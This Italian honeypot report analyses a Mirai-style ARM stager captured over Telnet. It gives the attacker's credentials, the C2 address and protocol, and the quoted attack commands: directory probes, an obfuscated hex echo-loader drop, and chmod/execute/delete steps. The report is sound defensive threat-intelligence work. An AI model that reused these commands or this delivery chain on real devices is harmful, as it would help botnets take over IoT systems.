# AEGIS // SENTINEL — Report Tecnico: Primo Deploy IoT Completo (`IPCAM-04`)

> [!IMPORTANT]
> Prima cattura end-to-end di uno **stager ELF ARMv7l** sul servizio Telnet (`:23`) del sensore `<IP-SENSORE>`, consegnato interamente via **inline hex echo-loader** dopo il superamento di tutti i check anti-honeypot.

---

## 1. Riepilogo Esecutivo

| Campo | Valore |
|---|---|
| **Data / Ora (UTC)** | `2026-12-02 21:47:12Z` (1° drop) · `2026-12-02 22:02:19Z` (2° drop identico) |
| **Sensore / Target** | `<IP-SENSORE>:23` (`IPCAM-04`, profilo BusyBox ARMv7l) |
| **IP Sorgente** | `183.109.238.204` (`AS4766 Korea Telecom`, Gunsan, KR) |
| **Credenziali usate** | `admin` / `admin` |
| **Canary Tag** | `HISILICON` (7° canary identificato, coerente con `HiSilicon-RTSP/2.1`) |
| **Tecnica di delivery** | Inline hex echo-loader (`echo -n${MONITOR}e '\x...' >> .d`, 21 chunk) |
| **Famiglia / Ruolo** | **Mirai-style ARM ELF echo-loader stager** |
| **Stato cattura** | Binary ricostruito integralmente (`1300` byte, 2 copie bit-identiche) |

---

## 2. Analisi Statica del Sample (`captured_d.elf`)

File ricostruito: [captured_d.elf](file:///home/dev/.gemini/antigravity/brain/c91514b4-fb0e-45a4-b6b3-5471005f85f3/scratch/captured_d.elf)  
Log grezzo della sessione: [chmod_session.jsonl](file:///home/dev/.gemini/antigravity/brain/c91514b4-fb0e-45a4-b6b3-5471005f85f3/scratch/chmod_session.jsonl)

### Hash crittografici
- **SHA-256**: `4174a452a465c4104c895d326cc6b2f31f3706b6ba5272c4baea2063802624f6`
- **SHA-1**: `a9e9978cdde3961f4e12313f39f2867b5fbe64fa`
- **MD5**: `91a5f6210cb1ef1be9eb158f8cc41b5a`
- **VirusTotal**: https://www.virustotal.com/gui/file/4174a452a465c4104c895d326cc6b2f31f3706b6ba5272c4baea2063802624f6
- **Threat Intel**: già censito su **MalwareBazaar** e **AbuseIPDB** come *ELF ARM echo-loader stager* (famiglia Mirai).

### Intestazione e sezioni ELF (`readelf -h -S`)
| Proprietà | Valore |
|---|---|
| **Magic** | `7f 45 4c 46 01 01 01 00` (`ELF32`, Little Endian, SYSV) |
| **Tipo / Architettura** | `EXEC` · `ARM` (EABI4, statically linked, stripped) |
| **Dimensione totale** | `1300` byte |
| **Entry point** | `0x8288` |
| **Sezione `.text`** | `736` byte (`0x2e0`) a offset `0xc0` (`AX`) |
| **Sezione `.got` / `.data`** | `16` byte / `4` byte (`WA`) |
| **Stringhe ASCII** | Solo metadati standard ELF (`aeabi`, `.shstrtab`, `.text`, `.tbss`, `.got`, `.data`, `.ARM.attributes`) |

> [!NOTE]
> Le dimensioni estremamente ridotte (`1.3 KB`, `.text` di `736` byte) confermano che `.d` non è l'agent finale ma uno **stager/downloader minimale**: eseguito come `./.d > .f`, scarica il binary principale su stdout redirezionato in `.f`, per poi avviarlo con argomento `telnet`.

### Reverse Engineering statico (`.text` + `.data`)

Dall'analisi del disassemblato ARM (`0x81b8–0x8288`) e della sezione `.data` (`0x103b0`):

| Indicatore estratto | Valore | Offset / Istruzione ARM |
|---|---|---|
| **C2 / Payload Server IP** | **`101.53.134.34`** | `.data` a `0x103b0` (`65 35 86 22`), caricato via `ldr r3, [pc, #0xa4]` → `0x8280` (`0x103b0`) → `sin_addr` |
| **Porta TCP** | **`2345`** | Literal pool a `0x8284` (`09 29`, big-endian = `0x0929`), scritto in `sin_port` (`[sp, #0x86]`) |
| **ASN / Geolocalizzazione C2** | **`AS132420 E2E NETWORKS`** | Delhi, India (`IN`) |
| **Protocollo stager** | **Mirai `dlr` (raw TCP)** | 1) `socket(AF_INET=2, SOCK_STREAM=1, 0)` → `connect(101.53.134.34:2345)`<br/>2) `write(sock, 0x04, 1)` (architettura ID `4` = ARMv7l)<br/>3) Loop `read(sock, buf, 128)` → `write(1, buf, n)` (scrive il payload finale su stdout `> .f`)<br/>4) `close(sock)` → `exit(5)` |

---

## 3. Catena di Attacco Catturata (Timeline)

```mermaid
flowchart LR
    A["Auth admin/admin"] --> B["Shell Probe<br/>sh, ping; sh"]
    B --> C["Canary & Arch<br/>busybox HISILICON<br/>cat /proc/self/exe"]
    C --> D["Writable Dir Hunt<br/>12 dir probes -> /root"]
    D --> E["CPU Check<br/>cat /proc/cpuinfo"]
    E --> F["Inline Hex Drop<br/>21 chunk -> .d (1300B)"]
    F --> G["Stage & Exec<br/>chmod 777 .d; ./.d > .f<br/>./.f telnet; rm -rf .d"]
```

### Dettaglio delle 6 fasi (1ª sessione, durata ~14 secondi)
1. **Accesso e shell discovery (`21:47:12Z–21:47:14Z`)**: login `admin/admin`, invio di `sh`, `shell`, `enable`, `system`, `ping; sh` per verificare il separatore `;` e il banner BusyBox.
2. **Fingerprinting BusyBox e binary reale (`21:47:14Z–21:47:15Z`)**: `/bin/busybox HISILICON` (canary) seguito da `/bin/busybox cat /proc/self/exe || cat /proc/self/exe` (passato grazie al fix `/proc/self/exe` + short-circuit `||`).
3. **Riconnessione e ricerca directory scrivibile (`21:47:15Z–21:47:18Z`)**: nuova sessione immediata dallo stesso IP; probe sequenziale su 12 directory (`/var`, `/var/tmp`, `/var/run`, `/dev`, `/dev/shm`, `/data`, `/etc`, `/mnt`, `/usr`, `/boot`, `/home`, `/root`) tramite `><dir>/.f && chmod 777 ... && cd <dir>/`, terminando in `/root/`.
4. **Verifica architettura (`21:47:19Z`)**: `/bin/busybox cat /proc/cpuinfo || cat /proc/cpuinfo` → rilevata CPU ARMv7l.
5. **Caricamento inline del binary (`21:47:20Z–21:47:26Z`)**: 21 comandi `echo -n${MONITOR}e '\x...' >> .d` (tecnica di offuscamento dei flag tramite variabile d'ambiente non definita `${MONITOR}` → `-ne`) per scrivere i `1300` byte esatti di `.d`.
6. **Esecuzione e pulizia (`21:47:26Z`)**: `/bin/busybox chmod 777 .d; ./.d > .f; /bin/busybox chmod 777 .f; ./.f telnet; rm -rf .d`. L'intera sequenza è stata ripetuta in modo identico 15 minuti dopo (`22:02:19Z–22:02:34Z`).

---

## 4. Impatto sul Sensore e Miglioramenti Introdotti

- **Telnet deploy rate**: salito al **12.5%** (dal 6.7% precedente) subito dopo i fix `cat /proc`, `/proc/self/exe` e metacaratteri shell.
- **Quarantena automatica attiva** in [iot.js](file:///home/dev/.gemini/antigravity/scratch/aegis-honeypot/shell/iot.js#L35-L143):
  - I futuri drop via **`echo_hex`** (anche con offuscamento `${VAR}`) e via **`wget`/`ftpget`** (HTTP/HTTPS) vengono salvati automaticamente in `/var/lib/aegis/samples/` con permessi **`0400` read-only** (limite `50MB`, timeout `10s`, blocco SSRF).
  - Ogni sample viene registrato in `/var/lib/aegis/downloads.jsonl` con `sha256`, `magic` bytes, architettura (`ELF ARM` / `ELF x86` / `ELF MIPS` / `Script` / `PE`) e path.
- **Digest aggiornato** in [aegis-digest.js](file:///home/dev/.gemini/antigravity/scratch/aegis-honeypot/intel/aegis-digest.js#L192-L215) con la metrica `Samples catturati (24h)` e il conteggio degli hash unici.
